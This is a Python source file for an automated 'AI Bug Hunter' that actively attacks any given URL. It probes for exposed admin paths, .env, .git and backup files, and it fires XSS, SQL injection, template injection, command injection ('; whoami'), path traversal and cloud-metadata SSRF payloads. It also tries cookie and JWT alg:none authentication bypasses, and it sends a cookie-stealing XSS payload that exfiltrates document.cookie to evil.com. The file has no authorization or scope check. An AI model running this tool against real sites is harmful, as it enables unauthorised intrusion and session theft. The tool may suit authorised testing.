import requests
import re
import time
import json
import os
import hashlib
from typing import Dict, List, Any, Tuple
from urllib.parse import urlparse, urljoin, parse_qs
from collections import defaultdict


class FullActiveAI:
    """Full Active AI Bug Hunter — tests everything, learns from findings,
    generates new attacks based on what it discovers."""

    def __init__(self, timeout=15, max_requests=500):
        self.timeout = timeout
        self.max_requests = max_requests
        self.request_count = 0
        self.session = requests.Session()
        self.session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        self.findings = []
        self.learned_patterns = defaultdict(list)
        self.discovered_endpoints = set()
        self.discovered_params = set()
        self.tech_fingerprint = {}
        self.cookie_jar = {}

    def full_scan(self, url: str) -> Dict:
        """Complete active scan — tests everything possible."""
        print(f"\n{'='*70}")
        print(f"  FULL ACTIVE AI SCAN: {url}")
        print(f"{'='*70}")

        start = time.time()
        self.findings = []
        self.request_count = 0

        # Phase 1: Reconnaissance
        print(f"\n  [PHASE 1] RECONNAISSANCE")
        print(f"  {'-'*50}")
        recon = self._recon(url)

        # Phase 2: Endpoint Discovery
        print(f"\n  [PHASE 2] ENDPOINT DISCOVERY")
        print(f"  {'-'*50}")
        endpoints = self._discover_all(url, recon['body'])

        # Phase 3: Parameter Discovery
        print(f"\n  [PHASE 3] PARAMETER DISCOVERY")
        print(f"  {'-'*50}")
        params = self._discover_params(url, recon['body'])

        # Phase 4: Active Testing
        print(f"\n  [PHASE 4] ACTIVE TESTING")
        print(f"  {'-'*50}")
        self._test_all(url, recon, endpoints, params)

        # Phase 5: Learn & Generate New Attacks
        print(f"\n  [PHASE 5] LEARNING & NEW ATTACK GENERATION")
        print(f"  {'-'*50}")
        new_attacks = self._learn_and_generate()

        # Phase 6: Execute New Attacks
        print(f"\n  [PHASE 6] EXECUTING NEW ATTACKS")
        print(f"  {'-'*50}")
        self._execute_new_attacks(url, new_attacks)

        elapsed = time.time() - start

        # Summary
        critical = sum(1 for f in self.findings if f.get('severity') == 'CRITICAL')
        high = sum(1 for f in self.findings if f.get('severity') == 'HIGH')
        medium = sum(1 for f in self.findings if f.get('severity') == 'MEDIUM')
        low = sum(1 for f in self.findings if f.get('severity') == 'LOW')

        print(f"\n{'='*70}")
        print(f"  SCAN COMPLETE")
        print(f"{'='*70}")
        print(f"  Time: {elapsed:.0f}s")
        print(f"  Requests: {self.request_count}")
        print(f"  Findings: {len(self.findings)}")
        print(f"    CRITICAL: {critical}")
        print(f"    HIGH: {high}")
        print(f"    MEDIUM: {medium}")
        print(f"    LOW: {low}")

        return {
            'url': url,
            'findings': self.findings,
            'total': len(self.findings),
            'critical': critical,
            'high': high,
            'medium': medium,
            'low': low,
            'requests': self.request_count,
            'time': elapsed,
            'endpoints': list(endpoints),
            'params': list(params),
            'tech': self.tech_fingerprint,
            'learned_patterns': dict(self.learned_patterns),
        }

    def _recon(self, url: str) -> Dict:
        """Phase 1: Gather information about target."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        result = {'url': url, 'base': base, 'headers': {}, 'body': '', 'status': 0}

        # Get main page
        try:
            resp = self.session.get(url, timeout=self.timeout, allow_redirects=True)
            result['headers'] = dict(resp.headers)
            result['body'] = resp.text
            result['status'] = resp.status_code
            self.request_count += 1

            print(f"    Status: {resp.status_code}")
            print(f"    Server: {resp.headers.get('Server', 'N/A')}")
            print(f"    Size: {len(resp.text)} bytes")

            # Fingerprint technology
            self.tech_fingerprint = self._fingerprint(resp.headers, resp.text)
            print(f"    Tech: {self.tech_fingerprint}")

            # Check security headers
            missing = []
            for h in ['Content-Security-Policy', 'X-Frame-Options', 'Strict-Transport-Security',
                       'X-Content-Type-Options', 'Referrer-Policy']:
                if h.lower() not in {k.lower() for k in resp.headers}:
                    missing.append(h)
            if missing:
                self._add_finding('HIGH', 'missing_headers', f'Missing security headers: {", ".join(missing)}', url)

            # Check for cookie flags
            for cookie in resp.cookies:
                issues = []
                if not cookie.has_nonstandard_attr('HttpOnly'):
                    issues.append('missing HttpOnly')
                if not cookie.secure:
                    issues.append('missing Secure')
                if issues:
                    self._add_finding('MEDIUM', 'insecure_cookie', f'Cookie {cookie.name}: {", ".join(issues)}', url)

        except Exception as e:
            print(f"    Error: {e}")

        return result

    def _discover_all(self, url: str, body: str) -> set:
        """Phase 2: Discover all endpoints."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        endpoints = set()
        endpoints.add(url)

        # Extract from HTML
        for pattern in [
            r'href=["\']([^"\']+)["\']',
            r'src=["\']([^"\']+)["\']',
            r'action=["\']([^"\']+)["\']',
            r'["\']/(api|admin|dashboard|login|register|config|debug|swagger)[^"\']*["\']',
            r'fetch\s*\(\s*["\']([^"\']+)["\']',
            r'axios\.\w+\s*\(\s*["\']([^"\']+)["\']',
        ]:
            for match in re.findall(pattern, body, re.I):
                if isinstance(match, tuple):
                    match = match[-1]
                full = urljoin(url, match)
                if urlparse(full).netloc == parsed.netloc:
                    endpoints.add(full.split('?')[0].split('#')[0])

        # Common paths to probe
        common_paths = [
            '/admin', '/admin/', '/admin/dashboard', '/administrator',
            '/login', '/register', '/api', '/api/v1', '/api/v2',
            '/dashboard', '/panel', '/manage', '/config', '/settings',
            '/debug', '/trace', '/actuator', '/health', '/status',
            '/swagger', '/swagger.json', '/api-docs', '/openapi.json',
            '/graphql', '/graphiql', '/.env', '/.git', '/.git/config',
            '/robots.txt', '/sitemap.xml', '/crossdomain.xml',
            '/wp-admin', '/wp-login.php', '/phpmyadmin',
            '/server-status', '/server-info', '/.htaccess', '/.htpasswd',
            '/backup', '/backup.sql', '/dump.sql', '/db',
            '/test', '/dev', '/staging', '/internal',
            '/console', '/shell', '/terminal',
        ]

        for path in common_paths:
            endpoints.add(urljoin(base, path))

        # Check robots.txt
        try:
            robots = self.session.get(urljoin(base, '/robots.txt'), timeout=self.timeout)
            self.request_count += 1
            if robots.status_code == 200:
                for line in robots.text.split('\n'):
                    if line.lower().startswith(('disallow:', 'allow:')):
                        path = line.split(':', 1)[1].strip()
                        if path and path != '/':
                            endpoints.add(urljoin(base, path))
        except:
            pass

        # Check sitemap.xml
        try:
            sitemap = self.session.get(urljoin(base, '/sitemap.xml'), timeout=self.timeout)
            self.request_count += 1
            if sitemap.status_code == 200:
                for loc in re.findall(r'<loc>([^<]+)</loc>', sitemap.text):
                    if urlparse(loc).netloc == parsed.netloc:
                        endpoints.add(loc)
        except:
            pass

        self.discovered_endpoints = endpoints
        print(f"    Discovered {len(endpoints)} endpoints")
        return endpoints

    def _discover_params(self, url: str, body: str) -> set:
        """Phase 3: Discover parameters."""
        params = set()

        # From URL query strings
        parsed = urlparse(url)
        if parsed.query:
            for p in parse_qs(parsed.query):
                params.add(p)

        # From forms
        for form_match in re.finditer(r'<form[^>]*>(.*?)</form>', body, re.DOTALL | re.I):
            form = form_match.group(1)
            for input_match in re.finditer(r'<input[^>]*name=["\']([^"\']+)["\']', form, re.I):
                params.add(input_match.group(1))

        # From JavaScript
        for pattern in [
            r'(?:params|query|data)\s*\.\s*(\w+)',
            r'["\'](\w+)["\']\s*:\s*(?:document\.|window\.|req\.|req\.body)',
            r'(?:getParameter|querySelector)\s*\(\s*["\']([^"\']+)["\']',
        ]:
            for match in re.findall(pattern, body, re.I):
                params.add(match)

        # Common parameters to test
        common_params = [
            'id', 'user_id', 'uid', 'account', 'order_id',
            'q', 'search', 'query', 'keyword', 'term',
            'url', 'redirect', 'next', 'return', 'goto', 'link',
            'file', 'path', 'page', 'template', 'include',
            'cmd', 'exec', 'command', 'host', 'ping',
            'callback', 'webhook', 'notify', 'return_url',
            'name', 'title', 'desc', 'message', 'comment',
            'token', 'key', 'secret', 'auth', 'session',
            'admin', 'role', 'level', 'privilege', 'access',
            'price', 'amount', 'total', 'quantity', 'discount',
            'type', 'mode', 'debug', 'test', 'format',
        ]
        for p in common_params:
            params.add(p)

        self.discovered_params = params
        print(f"    Discovered {len(params)} parameters")
        return params

    def _test_all(self, url: str, recon: Dict, endpoints: set, params: set):
        """Phase 4: Run all active tests."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Test 1: Admin endpoint access
        print(f"\n    [TEST 1] Admin Endpoint Access")
        self._test_admin_access(base, endpoints)

        # Test 2: Cookie auth bypass
        print(f"\n    [TEST 2] Cookie Auth Bypass")
        self._test_cookie_bypass(base, endpoints)

        # Test 3: Parameter injection
        print(f"\n    [TEST 3] Parameter Injection")
        self._test_param_injection(url, params)

        # Test 4: Header injection
        print(f"\n    [TEST 4] Header Injection")
        self._test_header_injection(url)

        # Test 5: CORS testing
        print(f"\n    [TEST 5] CORS Testing")
        self._test_cors(url)

        # Test 6: HTTP method testing
        print(f"\n    [TEST 6] HTTP Method Testing")
        self._test_methods(url, endpoints)

        # Test 7: Path traversal
        print(f"\n    [TEST 7] Path Traversal")
        self._test_path_traversal(url, params)

        # Test 8: SSRF testing
        print(f"\n    [TEST 8] SSRF Testing")
        self._test_ssrf(url, params)

        # Test 9: Open redirect
        print(f"\n    [TEST 9] Open Redirect")
        self._test_open_redirect(url, params)

        # Test 10: JWT testing
        print(f"\n    [TEST 10] JWT Testing")
        self._test_jwt(url, recon['body'])

    def _test_admin_access(self, base: str, endpoints: set):
        """Test if admin endpoints are accessible."""
        admin_paths = [e for e in endpoints if any(k in e.lower() for k in ['/admin', '/manage', '/panel', '/dashboard', '/internal'])]

        for path in list(admin_paths)[:20]:
            if self.request_count >= self.max_requests:
                break
            try:
                resp = self.session.get(path, timeout=self.timeout, allow_redirects=False)
                self.request_count += 1

                if resp.status_code == 200 and len(resp.text) > 500:
                    if not self._is_login_page(resp.text):
                        self._add_finding('CRITICAL', 'admin_no_auth', f'Admin endpoint accessible: {path}', path)
                        print(f"      [CRITICAL] {path} accessible!")
            except:
                continue
            time.sleep(0.1)

    def _test_cookie_bypass(self, base: str, endpoints: set):
        """Test cookie-based authentication bypass."""
        admin_paths = ['/admin', '/admin/dashboard', '/dashboard', '/panel', '/manage', '/api/admin']

        cookie_payloads = [
            {'user_id': '1', 'role': 'admin'},
            {'admin': 'true', 'authenticated': '1'},
            {'PHPSESSID': 'admin', 'session': 'admin'},
            {'access_level': '999', 'is_admin': '1'},
        ]

        for path in admin_paths[:10]:
            target = urljoin(base, path)
            if self.request_count >= self.max_requests:
                break

            # Get baseline
            try:
                baseline = self.session.get(target, timeout=self.timeout, allow_redirects=False)
                self.request_count += 1
                if baseline.status_code == 404:
                    continue
            except:
                continue

            for cookies in cookie_payloads:
                if self.request_count >= self.max_requests:
                    break
                try:
                    resp = self.session.get(target, cookies=cookies, timeout=self.timeout, allow_redirects=False)
                    self.request_count += 1

                    if resp.status_code == 200 and baseline.status_code != 200:
                        if not self._is_login_page(resp.text):
                            self._add_finding('CRITICAL', 'cookie_bypass', f'Cookie bypass on {path}: {baseline.status_code}->200', target)
                            print(f"      [CRITICAL] Cookie bypass: {path}!")

                    if resp.status_code == 200 and baseline.status_code == 200:
                        if abs(len(resp.text) - len(baseline.text)) > 500:
                            if not self._is_login_page(resp.text):
                                self._add_finding('HIGH', 'cookie_changes', f'Cookie changes response on {path}', target)
                                print(f"      [HIGH] Cookie changes: {path}")
                except:
                    continue
                time.sleep(0.1)

    def _test_param_injection(self, url: str, params: set):
        """Test parameter injection (XSS, SQLi, SSTI, etc.)."""
        payloads = {
            'xss': ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>', "'-alert(1)-'"],
            'sqli': ["' OR '1'='1", "' UNION SELECT NULL--", "1; WAITFOR DELAY '0:0:5'--"],
            'ssti': ['{{7*77777}}', '${7*77777}', '<%= 7*77777 %>'],
            'cmd': ['; whoami', '| whoami', '`whoami`'],
            'path': ['../../../etc/passwd', '..\\..\\..\\windows\\system32\\config\\sam'],
        }

        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        for param in list(params)[:20]:
            if self.request_count >= self.max_requests:
                break

            for ptype, pload_list in payloads.items():
                for payload in pload_list[:2]:
                    if self.request_count >= self.max_requests:
                        break
                    try:
                        test_url = f"{base_url}?{param}={payload}"
                        resp = self.session.get(test_url, timeout=self.timeout)
                        self.request_count += 1

                        # Check if payload reflected
                        if payload in resp.text and payload not in self.session.get(url, timeout=self.timeout).text:
                            self._add_finding('HIGH', f'{ptype}_reflection', f'{ptype.upper()} payload reflected in {param}', test_url)
                            print(f"      [HIGH] {ptype.upper()} reflection in {param}!")

                        # Check for SQL errors
                        if ptype == 'sqli':
                            sql_errors = ['sql syntax', 'mysql_', 'postgresql', 'sqlite', 'ORA-']
                            for err in sql_errors:
                                if err.lower() in resp.text.lower():
                                    self._add_finding('CRITICAL', 'sqli_error', f'SQL error in {param}: {err}', test_url)
                                    print(f"      [CRITICAL] SQLi error in {param}!")
                                    break

                        # Check for SSTI — use unique marker and baseline comparison
                        if ptype == 'ssti':
                            # Get baseline if not cached
                            if not hasattr(self, '_baseline_body'):
                                try:
                                    base_resp = self.session.get(url, timeout=self.timeout)
                                    self._baseline_body = base_resp.text
                                    self._baseline_len = len(base_resp.text)
                                    self.request_count += 1
                                except:
                                    self._baseline_body = ""
                                    self._baseline_len = 0
                            
                            # Only flag if response CHANGED from baseline
                            resp_len = len(resp.text)
                            if resp_len != self._baseline_len:
                                # Double-check with unique marker
                                unique_payload = "{{7*77777}}"  # = 54444329
                                try:
                                    unique_url = f"{base_url}?{param}={unique_payload}"
                                    unique_resp = self.session.get(unique_url, timeout=self.timeout)
                                    self.request_count += 1
                                    if "54444329" in unique_resp.text and "54444329" not in self._baseline_body:
                                        self._add_finding('CRITICAL', 'ssti', f'SSTI in {param}: confirmed with unique marker', test_url)
                                        print(f"      [CRITICAL] SSTI in {param}! (confirmed)")
                                except:
                                    pass

                    except:
                        continue
                    time.sleep(0.1)

    def _test_header_injection(self, url: str):
        """Test header injection."""
        headers_to_test = [
            {'Host': 'evil.com'},
            {'X-Forwarded-Host': 'evil.com'},
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Original-URL': '/admin'},
            {'X-Rewrite-URL': '/admin'},
        ]

        try:
            baseline = self.session.get(url, timeout=self.timeout)
            self.request_count += 1
        except:
            return

        for headers in headers_to_test:
            if self.request_count >= self.max_requests:
                break
            try:
                resp = self.session.get(url, headers=headers, timeout=self.timeout, allow_redirects=False)
                self.request_count += 1

                if resp.status_code != baseline.status_code:
                    self._add_finding('HIGH', 'header_injection', f'Header injection: {headers} changes status {baseline.status_code}->{resp.status_code}', url)
                    print(f"      [HIGH] Header injection: {list(headers.keys())[0]}!")

                if 'evil.com' in resp.text and 'evil.com' not in baseline.text:
                    self._add_finding('CRITICAL', 'host_injection', f'Host header injection reflected', url)
                    print(f"      [CRITICAL] Host injection reflected!")
            except:
                continue
            time.sleep(0.1)

    def _test_cors(self, url: str):
        """Test CORS configuration."""
        origins = ['https://evil.com', 'https://attacker.com', 'null']

        for origin in origins:
            if self.request_count >= self.max_requests:
                break
            try:
                resp = self.session.get(url, headers={'Origin': origin}, timeout=self.timeout)
                self.request_count += 1

                acao = resp.headers.get('Access-Control-Allow-Origin', '')
                acac = resp.headers.get('Access-Control-Allow-Credentials', '')

                if acao == '*':
                    self._add_finding('HIGH', 'cors_wildcard', 'CORS wildcard (*)', url)
                    print(f"      [HIGH] CORS wildcard!")
                    break

                if acao == origin:
                    severity = 'CRITICAL' if acac.lower() == 'true' else 'HIGH'
                    self._add_finding(severity, 'cors_reflect', f'CORS reflects {origin} (creds: {acac})', url)
                    print(f"      [{severity}] CORS reflects {origin}!")
            except:
                continue

    def _test_methods(self, url: str, endpoints: set):
        """Test HTTP methods."""
        methods = ['OPTIONS', 'PUT', 'DELETE', 'PATCH', 'TRACE']

        for method in methods:
            if self.request_count >= self.max_requests:
                break
            try:
                resp = self.session.request(method, url, timeout=self.timeout, allow_redirects=False)
                self.request_count += 1

                if resp.status_code == 200:
                    self._add_finding('MEDIUM', 'method_allowed', f'{method} method allowed on {url}', url)
                    print(f"      [MEDIUM] {method} allowed!")

                if method == 'TRACE' and resp.status_code == 200:
                    self._add_finding('HIGH', 'trace_enabled', 'TRACE method enabled — potential XST', url)
                    print(f"      [HIGH] TRACE enabled!")
            except:
                continue
            time.sleep(0.1)

    def _test_path_traversal(self, url: str, params: set):
        """Test path traversal."""
        traversal_payloads = ['../../../etc/passwd', '..\\..\\..\\windows\\system32\\config\\sam', '%2e%2e%2f%2e%2e%2f']

        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        path_params = [p for p in params if any(k in p.lower() for k in ['file', 'path', 'page', 'include', 'template'])]

        for param in path_params[:5]:
            for payload in traversal_payloads:
                if self.request_count >= self.max_requests:
                    break
                try:
                    test_url = f"{base_url}?{param}={payload}"
                    resp = self.session.get(test_url, timeout=self.timeout)
                    self.request_count += 1

                    if 'root:' in resp.text or '[boot loader]' in resp.text:
                        self._add_finding('CRITICAL', 'path_traversal', f'Path traversal in {param}', test_url)
                        print(f"      [CRITICAL] Path traversal in {param}!")
                        break
                except:
                    continue
                time.sleep(0.1)

    def _test_ssrf(self, url: str, params: set):
        """Test SSRF."""
        ssrf_payloads = ['http://169.254.169.254/latest/meta-data/', 'http://127.0.0.1', 'http://localhost']

        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        url_params = [p for p in params if any(k in p.lower() for k in ['url', 'redirect', 'callback', 'webhook', 'link', 'next', 'return'])]

        for param in url_params[:5]:
            for payload in ssrf_payloads:
                if self.request_count >= self.max_requests:
                    break
                try:
                    test_url = f"{base_url}?{param}={payload}"
                    resp = self.session.get(test_url, timeout=self.timeout)
                    self.request_count += 1

                    if 'ami-' in resp.text or 'instance-id' in resp.text:
                        self._add_finding('CRITICAL', 'ssrf', f'SSRF in {param}: {payload}', test_url)
                        print(f"      [CRITICAL] SSRF in {param}!")
                        break
                except:
                    continue
                time.sleep(0.1)

    def _test_open_redirect(self, url: str, params: set):
        """Test open redirect."""
        redirect_params = [p for p in params if any(k in p.lower() for k in ['url', 'redirect', 'next', 'return', 'goto', 'link'])]

        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        for param in redirect_params[:5]:
            if self.request_count >= self.max_requests:
                break
            try:
                test_url = f"{base_url}?{param}=https://evil.com"
                resp = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
                self.request_count += 1

                if resp.status_code in [301, 302, 303, 307, 308]:
                    location = resp.headers.get('Location', '')
                    if 'evil.com' in location:
                        self._add_finding('HIGH', 'open_redirect', f'Open redirect in {param}: {location}', test_url)
                        print(f"      [HIGH] Open redirect in {param}!")
            except:
                continue
            time.sleep(0.1)

    def _test_jwt(self, url: str, body: str):
        """Test JWT weaknesses."""
        jwt_pattern = r'eyJ[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9_-]*'
        jwts = re.findall(jwt_pattern, body)

        if jwts:
            self._add_finding('HIGH', 'jwt_exposed', f'{len(jwts)} JWT tokens in response', url)
            print(f"      [HIGH] JWT tokens exposed!")

            # Try alg:none bypass
            for jwt in jwts[:1]:
                parts = jwt.split('.')
                if len(parts) == 3:
                    # Create alg:none token
                    none_header = 'eyJhbGciOiJub25lIiwidHlwIjoiSldUInQ'
                    none_jwt = f'{none_header}.{parts[1]}.'
                    try:
                        resp = self.session.get(url, headers={'Authorization': f'Bearer {none_jwt}'}, timeout=self.timeout)
                        self.request_count += 1
                        if resp.status_code == 200:
                            self._add_finding('CRITICAL', 'jwt_none', 'JWT alg:none bypass works', url)
                            print(f"      [CRITICAL] JWT alg:none bypass!")
                    except:
                        pass

    def _learn_and_generate(self) -> List[Dict]:
        """Phase 5: Learn from findings and generate new attacks."""
        new_attacks = []

        # Learn from findings
        for finding in self.findings:
            ftype = finding.get('type', '')
            url = finding.get('url', '')

            # If we found cookie issues, try more cookie attacks
            if 'cookie' in ftype:
                self.learned_patterns['cookie_attacks'].append(finding)
                new_attacks.append({
                    'type': 'cookie_manipulation',
                    'url': url,
                    'payload': {'user_id': '1', 'admin': 'true', 'role': 'superadmin'},
                })

            # If we found injection, try more injection payloads
            if 'inject' in ftype or 'xss' in ftype or 'sqli' in ftype:
                self.learned_patterns['injection_attacks'].append(finding)
                new_attacks.append({
                    'type': 'injection',
                    'url': url,
                    'payload': '<img src=x onerror=fetch("https://evil.com/steal?c="+document.cookie)>',
                })

            # If we found admin access, try more admin paths
            if 'admin' in ftype:
                self.learned_patterns['admin_attacks'].append(finding)
                parsed = urlparse(url)
                base = f"{parsed.scheme}://{parsed.netloc}"
                for path in ['/superadmin', '/root', '/system', '/god', '/master']:
                    new_attacks.append({
                        'type': 'admin_probe',
                        'url': urljoin(base, path),
                    })

        # Generate novel attacks based on patterns
        if len(self.findings) > 3:
            # Multiple findings = likely vulnerable, try chaining
            new_attacks.append({
                'type': 'chain_attack',
                'description': 'Multiple vulnerabilities found — try chaining for higher impact',
            })

        print(f"    Generated {len(new_attacks)} new attacks from {len(self.findings)} findings")
        return new_attacks

    def _execute_new_attacks(self, url: str, attacks: List[Dict]):
        """Phase 6: Execute generated attacks."""
        for attack in attacks[:30]:
            if self.request_count >= self.max_requests:
                break

            atype = attack.get('type', '')
            target = attack.get('url', url)

            try:
                if atype == 'cookie_manipulation':
                    resp = self.session.get(target, cookies=attack['payload'], timeout=self.timeout, allow_redirects=False)
                    self.request_count += 1
                    if resp.status_code == 200 and not self._is_login_page(resp.text):
                        self._add_finding('CRITICAL', 'learned_cookie_bypass', f'Learned cookie bypass: {attack["payload"]}', target)
                        print(f"      [CRITICAL] Learned cookie bypass!")

                elif atype == 'injection':
                    resp = self.session.get(target, params={'q': attack['payload']}, timeout=self.timeout)
                    self.request_count += 1
                    if attack['payload'] in resp.text:
                        self._add_finding('HIGH', 'learned_injection', 'Learned injection reflected', target)
                        print(f"      [HIGH] Learned injection!")

                elif atype == 'admin_probe':
                    resp = self.session.get(target, timeout=self.timeout, allow_redirects=False)
                    self.request_count += 1
                    if resp.status_code == 200 and not self._is_login_page(resp.text):
                        self._add_finding('HIGH', 'learned_admin', f'Admin path found: {target}', target)
                        print(f"      [HIGH] Admin path: {target}!")

            except:
                continue
            time.sleep(0.1)

    def _fingerprint(self, headers: Dict, body: str) -> Dict:
        """Fingerprint technology stack."""
        tech = {'server': headers.get('Server', 'unknown')}
        body_lower = body.lower()[:10000]

        if 'wp-content' in body_lower or 'wp-includes' in body_lower:
            tech['cms'] = 'WordPress'
        if 'react' in body_lower or '__NEXT_DATA__' in body_lower:
            tech['framework'] = 'React/Next.js'
        if 'vue' in body_lower or 'nuxt' in body_lower:
            tech['framework'] = 'Vue/Nuxt'
        if 'angular' in body_lower:
            tech['framework'] = 'Angular'
        if '.php' in body_lower:
            tech['language'] = 'PHP'
        if 'django' in body_lower or 'csrfmiddlewaretoken' in body_lower:
            tech['language'] = 'Python/Django'

        return tech

    def _is_login_page(self, body: str) -> bool:
        """Check if response is a login page."""
        indicators = ['login', 'sign in', 'password', 'username', 'email', 'masuk', 'daftar']
        body_lower = body.lower()
        return sum(1 for i in indicators if i in body_lower) >= 2

    def _add_finding(self, severity: str, ftype: str, detail: str, url: str):
        """Add a finding."""
        self.findings.append({
            'severity': severity,
            'type': ftype,
            'detail': detail,
            'url': url,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
            'confidence': 0.9 if severity == 'CRITICAL' else 0.7 if severity == 'HIGH' else 0.5,
        })

    def generate_report(self, result: Dict) -> str:
        """Generate full report."""
        url = result['url']
        findings = result['findings']

        report = f"""# AI Bug Hunter — Full Active Scan Report

**Target:** {url}
**Date:** {time.strftime('%Y-%m-%d %H:%M:%S')}
**Requests:** {result['requests']}
**Time:** {result['time']:.0f}s

---

## Executive Summary

| Severity | Count |
|----------|-------|
| CRITICAL | {result['critical']} |
| HIGH | {result['high']} |
| MEDIUM | {result['medium']} |
| LOW | {result['low']} |

**Total Findings:** {result['total']}

---

## Findings

"""
        for i, f in enumerate(findings, 1):
            report += f"### {i}. [{f['severity']}] {f['type']}\n"
            report += f"- **Detail:** {f['detail']}\n"
            report += f"- **URL:** {f['url']}\n"
            report += f"- **Confidence:** {f['confidence']*100:.0f}%\n\n"

        report += "---\n*Generated by AI Bug Hunter Full Active Tester*\n"
        return report
